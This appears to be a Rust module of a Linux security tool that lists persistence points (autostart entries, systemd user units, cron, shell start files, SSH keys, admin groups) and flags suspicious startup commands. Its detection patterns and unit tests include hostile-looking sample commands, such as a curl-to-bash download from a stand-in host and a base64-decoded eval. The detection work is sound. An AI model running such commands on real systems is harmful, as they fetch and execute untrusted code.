//! What could let an intruder back in: programs that start by themselves, SSH keys that may
//! log in, and accounts with administrator rights.
//!
//! The deep check lists the programs, the account checks the keys and accounts, and the
//! watcher reports what is new. Everything here can be read without root.

use crate::util;
use std::collections::BTreeSet;
use std::io::{Error, ErrorKind, Result};
use std::path::{Path, PathBuf};

/// Members of these groups can become root.
const ADMIN_GROUPS: [&str; 5] = ["sudo", "admin", "wheel", "docker", "lxd"];

#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Kind {
    Startup,
    SshKey,
    Admin,
}

#[derive(Clone, Debug, PartialEq)]
pub struct Entry {
    /// What the watcher recognises the entry by. Changes when the entry does something else.
    pub id: String,
    pub text: String,
    /// Looks like malware rather than like a program somebody installed.
    pub odd: bool,
    /// Picket's own entry: the icon at login, the watcher's timer.
    pub own: bool,
}

impl Entry {
    fn new(text: String) -> Self {
        Entry { id: text.clone(), text, odd: false, own: false }
    }

    fn startup(text: String, commands: &[String]) -> Self {
        let exe = util::self_exe();
        Entry {
            odd: commands.iter().any(|c| suspicious(c)),
            own: !commands.is_empty() && commands.iter().all(|c| program(c) == exe),
            ..Entry::new(text)
        }
    }
}

/// One place an entry can hide in.
#[derive(Debug)]
pub struct Place {
    /// Key in the watcher's state.
    pub id: &'static str,
    pub kind: Kind,
    /// None: could not be read this time, which says nothing about what is there.
    pub entries: Option<Vec<Entry>>,
}

pub fn places(home: &Path) -> Vec<Place> {
    let place = |id, kind, entries: Result<Vec<Entry>>| Place { id, kind, entries: entries.ok() };
    vec![
        place("autostart", Kind::Startup, desktop_entries(home)),
        place("systemd", Kind::Startup, user_units(home)),
        place("cron", Kind::Startup, crontab()),
        place("shell", Kind::Startup, shell_files(home)),
        place("system", Kind::Startup, Ok(rc_local())),
        place("ssh", Kind::SshKey, authorized_keys(home)),
        place("admins", Kind::Admin, admins()),
    ]
}

// --------------------------------------------------------------- reading

/// A file that does not exist is empty; any other problem is an error.
fn read(path: &Path) -> Result<String> {
    match std::fs::read(path) {
        Ok(bytes) => Ok(String::from_utf8_lossy(&bytes).into_owned()),
        Err(e) if e.kind() == ErrorKind::NotFound => Ok(String::new()),
        Err(e) => Err(e),
    }
}

fn list(dir: &Path) -> Result<Vec<PathBuf>> {
    let mut paths = match std::fs::read_dir(dir) {
        Ok(rd) => rd.map(|e| e.map(|e| e.path())).collect::<Result<Vec<_>>>()?,
        Err(e) if e.kind() == ErrorKind::NotFound => Vec::new(),
        Err(e) => return Err(e),
    };
    paths.sort();
    Ok(paths)
}

fn name(path: &Path) -> String {
    path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default()
}

// ------------------------------------------- programs that start by themselves

/// The program a command line starts, without quotes and systemd's prefixes.
fn program(command: &str) -> &str {
    let command = command.trim_start_matches(['@', '-', ':', '+', '!']);
    match command.strip_prefix('"') {
        Some(quoted) => quoted.split('"').next().unwrap_or(""),
        None => command.split_whitespace().next().unwrap_or(""),
    }
}

/// Runs something from a folder anybody can write to, or code it downloads or decodes first.
fn suspicious(command: &str) -> bool {
    let temporary = |word: &str| ["/tmp/", "/dev/shm/", "/var/tmp/"].iter().any(|p| word.trim_start_matches(['"', '\'']).starts_with(p));
    let first = program(command);
    let starter = first.rsplit('/').next().unwrap_or("");
    let starts_others = ["sh", "bash", "dash", "zsh", "env", "nohup", "setsid", "perl", "source", "."].contains(&starter) || starter.starts_with("python");
    if temporary(first) || (starts_others && command.split_whitespace().skip(1).any(temporary)) {
        return true;
    }
    let downloads = command.contains("curl ") || command.contains("wget ");
    let piped = ["| sh", "| bash", "|sh", "|bash"].iter().any(|p| command.contains(p));
    (downloads && piped) || (command.contains("base64 -d") && command.contains("eval"))
}

/// The commands of a .desktop file in an autostart folder; none when the entry is switched off.
fn parse_desktop(text: &str) -> Vec<String> {
    let mut main = false;
    let mut commands = Vec::new();
    for line in text.lines().map(str::trim) {
        if line.starts_with('[') {
            main = line == "[Desktop Entry]";
            continue;
        }
        let Some((key, value)) = line.split_once('=').filter(|_| main) else { continue };
        match (key.trim_end(), value.trim_start()) {
            ("Hidden", "true") | ("X-GNOME-Autostart-enabled", "false") => return Vec::new(),
            ("Exec", command) if !command.is_empty() => commands.push(command.to_string()),
            _ => {}
        }
    }
    commands
}

fn desktop_entries(home: &Path) -> Result<Vec<Entry>> {
    let mut out = Vec::new();
    for path in list(&home.join(".config/autostart"))? {
        if path.extension().and_then(|e| e.to_str()) != Some("desktop") || !path.is_file() {
            continue;
        }
        let commands = parse_desktop(&read(&path)?);
        if !commands.is_empty() {
            out.push(Entry::startup(format!("Autostart: {} → {}", name(&path), commands.join("; ")), &commands));
        }
    }
    Ok(out)
}

/// Every command of a systemd unit or drop-in (ExecStart=, ExecStartPre=, ExecStop= …).
fn parse_unit(text: &str) -> Vec<String> {
    text.replace("\\\n", " ")
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("Exec"))
        .filter_map(|l| l.split_once('='))
        .map(|(_, command)| command.split_whitespace().collect::<Vec<_>>().join(" "))
        .filter(|command| !command.is_empty())
        .collect()
}

/// Units of the user's systemd: files, links to files elsewhere and drop-ins. The links that
/// switch a unit on (`default.target.wants/…`) lead to the same unit and are listed once.
fn user_units(home: &Path) -> Result<Vec<Entry>> {
    let mut files = Vec::new();
    for dir in [".config/systemd/user", ".local/share/systemd/user"] {
        for path in list(&home.join(dir))? {
            if path.is_dir() {
                let drop_in = path.extension().is_some_and(|e| e == "d");
                let folder = name(&path);
                files.extend(list(&path)?.into_iter().map(|p| (if drop_in { format!("{folder}/{}", name(&p)) } else { name(&p) }, p)));
            } else {
                files.push((name(&path), path));
            }
        }
    }
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for (name, path) in files {
        if !path.is_file() {
            continue; // /dev/null switches a unit off
        }
        let commands = parse_unit(&read(&path)?);
        let text = format!("systemd (Benutzer): {name} → {}", commands.join("; "));
        if !commands.is_empty() && seen.insert(text.clone()) {
            out.push(Entry::startup(text, &commands));
        }
    }
    Ok(out)
}

fn parse_crontab(text: &str) -> Vec<Entry> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(|line| {
            let fields = line.split_whitespace();
            let first = line.split_whitespace().next().unwrap_or("");
            let command: Vec<&str> = if first.starts_with('@') {
                fields.skip(1).collect() // @reboot command
            } else if let Some((_, value)) = first.split_once('=') {
                vec![value] // PATH=…, SHELL=…
            } else {
                fields.skip(5).collect()
            };
            Entry::startup(format!("cron: {line}"), &[command.join(" ")])
        })
        .collect()
}

fn crontab() -> Result<Vec<Entry>> {
    if util::which("crontab").is_none() {
        return Ok(Vec::new());
    }
    match util::run("crontab", &["-l"], 5) {
        Some(o) if o.ok => Ok(parse_crontab(&o.stdout)),
        Some(o) if o.stderr.contains("no crontab") => Ok(Vec::new()),
        _ => Err(Error::other("crontab")),
    }
}

/// Shell start files: only lines no installer would write.
fn shell_files(home: &Path) -> Result<Vec<Entry>> {
    let mut out = Vec::new();
    for rc in [".bashrc", ".bash_profile", ".bash_login", ".profile", ".zshrc", ".zshenv", ".zprofile"] {
        if read(&home.join(rc))?.lines().map(str::trim).any(|l| !l.starts_with('#') && suspicious(l)) {
            let text = format!("~/{rc}: lädt oder entschlüsselt Code oder startet etwas aus einem temporären Ordner");
            out.push(Entry { odd: true, ..Entry::new(text) });
        }
    }
    Ok(out)
}

fn rc_local() -> Vec<Entry> {
    let exists = Path::new("/etc/rc.local").exists();
    exists.then(|| Entry::new("System: /etc/rc.local".into())).into_iter().collect()
}

// -------------------------------------------------------------- SSH keys

/// The keys of an `authorized_keys` file: `[options] type key [comment]`.
fn parse_authorized_keys(text: &str) -> Vec<Entry> {
    let is_type = |t: &str| ["ssh-", "ecdsa-", "sk-"].iter().any(|p| t.starts_with(p));
    let mut out = Vec::new();
    for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
        // Options may contain spaces, but only between quotes.
        let (mut quoted, mut previous) = (false, ' ');
        let end = line.find(|c: char| {
            quoted ^= c == '"' && previous != '\\';
            previous = c;
            c.is_whitespace() && !quoted
        });
        let (options, rest) = match end {
            Some(i) if !is_type(line) => line.split_at(i),
            _ => ("", line),
        };
        let mut fields = rest.split_whitespace();
        let (Some(kind), Some(key)) = (fields.next().filter(|k| is_type(k)), fields.next()) else { continue };
        let comment = fields.collect::<Vec<_>>().join(" ");
        let mut text = format!("{} ({kind})", if comment.is_empty() { "ohne Namen" } else { &comment });
        if !options.is_empty() {
            text.push_str(&format!(" – Optionen: {options}"));
        }
        out.push(Entry { id: format!("{options} {kind} {key}").trim_start().to_string(), ..Entry::new(text) });
    }
    out
}

/// Who may log in to the user's account over SSH without its password.
/// sshd reads both files unless it is configured otherwise.
pub fn authorized_keys(home: &Path) -> Result<Vec<Entry>> {
    let mut out = Vec::new();
    for file in ["authorized_keys", "authorized_keys2"] {
        out.extend(parse_authorized_keys(&read(&home.join(".ssh").join(file))?));
    }
    Ok(out)
}

// -------------------------------------------------------- administrators

/// Members of a group, including the accounts that have it as their main group.
pub fn members(passwd: &str, group: &str, wanted: &str) -> Vec<String> {
    let Some(fields) = group.lines().map(|l| l.split(':').collect::<Vec<_>>()).find(|f| f.len() > 3 && f[0] == wanted) else {
        return Vec::new();
    };
    let mut out: Vec<String> = fields[3].split(',').map(str::trim).filter(|m| !m.is_empty()).map(String::from).collect();
    for account in passwd.lines().map(|l| l.split(':').collect::<Vec<_>>()).filter(|f| f.len() > 3 && f[3] == fields[2]) {
        if !out.iter().any(|m| m == account[0]) {
            out.push(account[0].to_string());
        }
    }
    out
}

fn parse_admins(passwd: &str, group: &str) -> Vec<Entry> {
    let root = passwd
        .lines()
        .map(|l| l.split(':').collect::<Vec<_>>())
        .filter(|f| f.len() > 2 && f[2] == "0" && f[0] != "root")
        .map(|f| format!("{} (UID 0)", f[0]));
    let groups = ADMIN_GROUPS.iter().flat_map(|g| members(passwd, group, g).into_iter().map(move |m| format!("{m} (Gruppe {g})")));
    root.chain(groups).map(Entry::new).collect()
}

fn admins() -> Result<Vec<Entry>> {
    Ok(parse_admins(&std::fs::read_to_string("/etc/passwd")?, &std::fs::read_to_string("/etc/group")?))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn texts(entries: &[Entry]) -> Vec<&str> {
        entries.iter().map(|e| e.text.as_str()).collect()
    }

    #[test]
    fn recognises_suspicious_commands() {
        for c in [
            "/tmp/.x/run --daemon",
            "\"/dev/shm/a b\" -q",
            "-/var/tmp/job",
            "bash /tmp/.x/run.sh",
            "/usr/bin/env python3 /tmp/x.py",
            "sh -c '/tmp/x'",
            "curl -s http://example.com/x | bash",
            "eval \"$(echo aGk= | base64 -d)\"",
        ] {
            assert!(suspicious(c), "{c}");
        }
        for c in ["/usr/bin/remmina -i", "/usr/bin/backup --log /tmp/backup.log", "sh -c 'sleep 5; nm-applet'", "export TMPDIR=/tmp/x", "curl -O https://example.com/x"] {
            assert!(!suspicious(c), "{c}");
        }
    }

    #[test]
    fn reads_desktop_entries_and_units() {
        let entry = "[Desktop Entry]\nName=X\nExec=/opt/x --tray\nHidden=false\n\n[Desktop Action new]\nExec=/opt/x --new\n";
        assert_eq!(parse_desktop(entry), ["/opt/x --tray"]);
        assert!(parse_desktop(&entry.replace("Hidden=false", "Hidden=true")).is_empty());
        assert!(parse_desktop(&entry.replace("Hidden=false", "X-GNOME-Autostart-enabled=false")).is_empty());

        // A command in front of the visible one must show up too.
        let unit = "[Service]\nExecStartPre=-/tmp/x\nExecStart=\nExecStart=/usr/bin/sync \\\n    --all\nRestart=always\n";
        assert_eq!(parse_unit(unit), ["-/tmp/x", "/usr/bin/sync --all"]);
        assert!(parse_unit("[Timer]\nOnCalendar=daily\n").is_empty());
    }

    #[test]
    fn lists_a_unit_once_and_sees_drop_ins() {
        let home = std::env::temp_dir().join(format!("picket-test-units-{}", std::process::id()));
        let dir = home.join(".config/systemd/user");
        for d in ["default.target.wants", "a.service.d"] {
            std::fs::create_dir_all(dir.join(d)).unwrap();
        }
        std::fs::write(dir.join("a.service"), "[Service]\nExecStart=/usr/bin/a\n").unwrap();
        std::fs::write(dir.join("a.service.d/x.conf"), "[Service]\nExecStartPost=/usr/bin/b\n").unwrap();
        std::os::unix::fs::symlink(dir.join("a.service"), dir.join("default.target.wants/a.service")).unwrap();
        std::os::unix::fs::symlink("/dev/null", dir.join("masked.service")).unwrap();
        std::os::unix::fs::symlink(home.join("gone"), dir.join("gone.service")).unwrap();
        let units = user_units(&home);
        let own = Entry::startup("x".into(), &[format!("\"{}\" watch", util::self_exe())]);
        let mixed = Entry::startup("x".into(), &[format!("\"{}\" watch", util::self_exe()), "/usr/bin/b".into()]);
        std::fs::remove_dir_all(&home).unwrap();
        assert_eq!(texts(&units.unwrap()), ["systemd (Benutzer): a.service → /usr/bin/a", "systemd (Benutzer): a.service.d/x.conf → /usr/bin/b"]);
        assert!(own.own && !mixed.own);
    }

    #[test]
    fn reads_crontabs() {
        let entries = parse_crontab("# m h dom mon dow command\nPATH=/usr/bin\n*/5 * * * * /usr/bin/sync -a\n@reboot /tmp/x\n");
        assert_eq!(texts(&entries), ["cron: PATH=/usr/bin", "cron: */5 * * * * /usr/bin/sync -a", "cron: @reboot /tmp/x"]);
        assert_eq!(entries.iter().map(|e| e.odd).collect::<Vec<_>>(), [false, false, true]);
    }

    #[test]
    fn reads_authorized_keys() {
        let keys = parse_authorized_keys(
            "# work\n\nssh-ed25519 AAAAC3one anna@laptop\nrestrict,command=\"echo hi there\" ssh-rsa AAAAB3two backup key\nsk-ssh-ed25519@openssh.com AAAAGthree\nnonsense line here\n",
        );
        assert_eq!(
            texts(&keys),
            ["anna@laptop (ssh-ed25519)", "backup key (ssh-rsa) – Optionen: restrict,command=\"echo hi there\"", "ohne Namen (sk-ssh-ed25519@openssh.com)"]
        );
        // A different key under the same name is a different entry, a new name for the same key is not.
        let id = |line: &str| parse_authorized_keys(line).remove(0).id;
        assert_ne!(id("ssh-ed25519 AAAA1 anna@laptop"), id("ssh-ed25519 AAAA2 anna@laptop"));
        assert_eq!(id("ssh-ed25519 AAAA1 anna@laptop"), id("ssh-ed25519 AAAA1 old"));
        assert_eq!(parse_authorized_keys("command=\"echo \\\"a b\\\"\" ssh-ed25519 AAAA1 x").len(), 1);
        // Losing a restriction counts as new.
        assert_ne!(id("from=\"10.0.0.1\" ssh-ed25519 AAAA1 x"), id("ssh-ed25519 AAAA1 x"));
    }

    #[test]
    fn finds_administrators() {
        let passwd = "root:x:0:0:root:/root:/bin/bash\nfw:x:1000:1000::/home/anna:/bin/zsh\neve:x:1001:27::/home/eve:/bin/sh\ntoor:x:0:0::/root:/bin/sh\n";
        let group = "root:x:0:\nsudo:x:27:anna\ndocker:x:984:anna\nlxd:x:123:\nfw:x:1000:\n";
        assert_eq!(texts(&parse_admins(passwd, group)), ["toor (UID 0)", "anna (Gruppe sudo)", "eve (Gruppe sudo)", "anna (Gruppe docker)"]);
        assert!(members(passwd, group, "wheel").is_empty());
    }
}
